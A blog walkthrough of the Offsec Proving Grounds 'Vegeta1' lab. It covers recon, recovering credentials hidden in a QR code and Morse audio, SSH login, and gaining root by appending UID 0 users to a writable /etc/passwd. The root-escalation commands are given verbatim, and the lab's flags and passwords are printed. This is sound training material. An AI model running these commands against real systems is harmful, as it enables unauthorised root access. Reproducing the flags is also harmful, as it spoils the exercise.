---
layout: post
title: "Offsec Proving Grounds - Vegeta1 Walkthrough"
subtitle: "Easy Difficulty"
date: 2026-10-11
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, steganography, morse-code, qr-code, passwd-write]
img: ":2026-10-11-vegeta1/Pasted-image-20261011162117.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**vegeta1** — Linux · Easy Difficulty

Attack surface: steganography, morse-code, qr-code, passwd-write, credential-disclosure.

**local.txt:** ``a880ae08d2eca7486b55321f54c6b532` — trunks`
**proof.txt:** ``0e2dd7b7b239dc867e45120e30fec6ec` — root`

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Credentials hidden in Morse code audio | Apache 2.4.38 / /bulma/hahahaha.wav | SSH access as trunks |
| QR code with password in double-encoded base64 | /find_me (via robots.txt) | Hints steghide passphrase |
| /etc/passwd writable by trunks | Linux file permissions | Root via new UID 0 user |

## Findings

**Attack chain:**

1. Nmap → ports 22 (SSH) and 80 (HTTP)
2. `robots.txt` → `/find_me` → double base64-encoded PNG → QR code → `password: topshellv`
3. Directory fuzzing → `/bulma/hahahaha.wav` → Morse code audio → `trunks:u$3r`
4. SSH as trunks → local.txt
5. `/etc/passwd` owned by trunks (writable) → append new UID 0 user → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.9p1 Debian 10+deb10u2 |
| 80 | HTTP | Apache 2.4.38 (Debian) |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

## Enumeration

### Web — robots.txt

```bash
curl -s http://192.168.196.73/robots.txt
# → /find_me
curl -s http://192.168.196.73/find_me
```

`/find_me` returned a double base64-encoded string. Decoded twice to get a QR code PNG:

```bash
echo "<base64>" | base64 -d | base64 -d > image.png
```

Scanned QR code → `password: topshellv`

### Directory Fuzzing

```bash
feroxbuster -u http://192.168.196.73 -C 403 404 405 503 -x php,txt,html -t 5 -r -q
```

Found: `/bulma/` — directory listing with `hahahaha.wav`

```bash
wget http://192.168.196.73/bulma/hahahaha.wav
```

### Morse Code Audio

Decoded `hahahaha.wav` using online Morse decoder → `TRUNKS PASSWORD U$3R`

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| trunks | `u$3r` | Morse code in hahahaha.wav |
| Tom | `Password@973` | .bash_history (pre-computed hash: `ad7t5uIalqMws`) |

---

## Initial Foothold

### SSH as trunks

```bash
ssh trunks@192.168.196.73
# password: u$3r
```

```bash
cat /home/trunks/local.txt
# a880ae08d2eca7486b55321f54c6b532
```

---

## Privilege Escalation

### /etc/passwd writable by trunks

```bash
ls -la /etc/passwd
# -rw-r--r-- 1 trunks root 1486 ... /etc/passwd
```

trunks owns `/etc/passwd` — can append a new root-level user.

### Method 1 — use pre-computed hash from .bash_history (intended path)

```bash
cat .bash_history
# echo "Tom:ad7t5uIalqMws:0:0:User_like_root:/root:/bin/bash" >> /etc/passwd

echo "Tom:ad7t5uIalqMws:0:0:User_like_root:/root:/bin/bash" >> /etc/passwd
su Tom
# password: Password@973
```

### Method 2 — generate own hash

```bash
echo "r00t:$(openssl passwd -1 hacked):0:0:root:/root:/bin/bash" >> /etc/passwd
su r00t
# password: hacked
```

```bash
cat /root/proof.txt
# 0e2dd7b7b239dc867e45120e30fec6ec
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

![:img](:2026-10-11-vegeta1/Pasted-image-20261011173839.png)